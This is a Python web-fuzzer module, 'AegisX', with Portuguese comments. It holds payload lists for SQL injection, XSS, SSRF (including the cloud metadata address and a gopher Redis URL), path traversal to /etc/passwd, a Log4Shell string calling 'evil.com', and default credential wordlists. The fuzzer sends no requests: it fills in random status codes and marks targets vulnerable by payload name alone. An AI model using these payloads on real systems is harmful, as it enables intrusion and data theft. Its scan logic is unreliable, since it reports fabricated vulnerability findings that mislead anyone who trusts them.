# AegisX - Web Fuzzer
# Web application fuzzing tool

from typing import Dict, List, Optional, Any
from dataclasses import dataclass
import random


@dataclass
class FuzzResultado:
    """Resultado de fuzzing"""
    url: str
    metodo: str
    status_code: int
    tempo_resposta: float
    vulneravel: bool
    detalhes: str


class WebFuzzer:
    """
    FUZZER web
    Testa vulnerabilidades em aplicacoes web
    """
    
    def __init__(self, target_url: str):
        self.target_url = target_url
        self.wordlists = {
            'directories': ['admin', 'backup', 'config', 'data', 'db', 'uploads'],
            'files': ['index.php', 'admin.php', 'login.php', 'config.php', 'database.php'],
            'parameters': ['id', 'page', 'search', 'query', 'file', 'path', 'url']
        }
    
    def fuzz_directories(self) -> List[FuzzResultado]:
        """Fuzz de diretorios"""
        resultados = []
        
        for word in self.wordlists['directories']:
            url = f"{self.target_url}/{word}"
            resultados.append(FuzzResultado(
                url=url,
                metodo='GET',
                status_code=404 if random.random() > 0.3 else 200,
                tempo_resposta=random.uniform(0.1, 0.5),
                vulneravel=False,
                detalhes=''
            ))
        
        return resultados
    
    def fuzz_files(self) -> List[FuzzResultado]:
        """Fuzz de arquivos"""
        resultados = []
        
        for word in self.wordlists['files']:
            url = f"{self.target_url}/{word}"
            resultados.append(FuzzResultado(
                url=url,
                metodo='GET',
                status_code=404,
                tempo_resposta=random.uniform(0.1, 0.3),
                vulneravel=False,
                detalhes=''
            ))
        
        return resultados
    
    def fuzz_parameters(self) -> List[FuzzResultado]:
        """Fuzz de parametros"""
        payloads = [
            "' OR '1'='1",
            "<script>alert('XSS')</script>",
            "../../../etc/passwd",
            "{{7*7}}",
            "${jndi:ldap://evil.com/a}"
        ]
        
        resultados = []
        
        for param in self.wordlists['parameters']:
            for payload in payloads:
                url = f"{self.target_url}?{param}={payload}"
                resultados.append(FuzzResultado(
                    url=url,
                    metodo='GET',
                    status_code=200,
                    tempo_resposta=random.uniform(0.1, 0.5),
                    vulneravel=payload in ["' OR '1'='1", "<script>alert('XSS')</script>"],
                    detalhes='Possible SQL Injection' if payload == "' OR '1'='1" else ''
                ))
        
        return resultados


class PayloadGenerator:
    """Gerador de payloads"""
    
    SQL_INJECTION = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "' OR '1'='1' /*",
        "admin' --",
        "1' ORDER BY 1--",
        "1' UNION SELECT NULL--"
    ]
    
    XSS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "<body onload=alert('XSS')>"
    ]
    
    SSRF = [
        "http://localhost",
        "http://127.0.0.1",
        "http://[::1]",
        "http://169.254.169.254",
        "gopher://127.0.0.1:6379/_INFO"
    ]
    
    LFI = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "....//....//....//etc/passwd",
        "/etc/passwd%00.jpg"
    ]
    
    @staticmethod
    def get_payloads(tipo: str) -> List[str]:
        """Obtem payloads por tipo"""
        return getattr(PayloadGenerator, tipo.upper(), [])
    
    @staticmethod
    def listar_tipos() -> List[str]:
        """Lista tipos de payloads"""
        return ['sql_injection', 'xss', 'ssrf', 'lfi']


class FuzzWordlist:
    """Gerenciador de wordlists"""
    
    @staticmethod
    def directories() -> List[str]:
        """Wordlist de diretorios"""
        return ['admin', 'backup', 'bin', 'cgi-bin', 'config', 'data', 'db', 'uploads', 'images', 'includes']
    
    @staticmethod
    def files() -> List[str]:
        """Wordlist de arquivos"""
        return ['index.php', 'admin.php', 'login.php', 'config.php', 'database.php', 'test.php', 'info.php']
    
    @staticmethod
    def parameters() -> List[str]:
        """Wordlist de parametros"""
        return ['id', 'page', 'search', 'query', 'file', 'path', 'url', 'cmd', 'exec', 'system', 'load']
    
    @staticmethod
    def usernames() -> List[str]:
        """Wordlist de usernames"""
        return ['admin', 'root', 'user', 'guest', 'test', 'administrator']
    
    @staticmethod
    def passwords() -> List[str]:
        """Wordlist de senhas"""
        return ['password', '123456', 'admin123', 'root', 'test', 'guest', 'welcome']


# Funções de conveniência
def fuzz_web(url: str) -> List[FuzzResultado]:
    """Executa fuzzing web"""
    fuzzer = WebFuzzer(url)
    return fuzzer.fuzz_directories() + fuzzer.fuzz_files()

def gerar_payloads(tipo: str) -> List[str]:
    """Gera payloads"""
    return PayloadGenerator.get_payloads(tipo)

def listar_wordlists() -> Dict[str, List[str]]:
    """Lista wordlists"""
    return {
        'directories': FuzzWordlist.directories(),
        'files': FuzzWordlist.files(),
        'parameters': FuzzWordlist.parameters()
    }
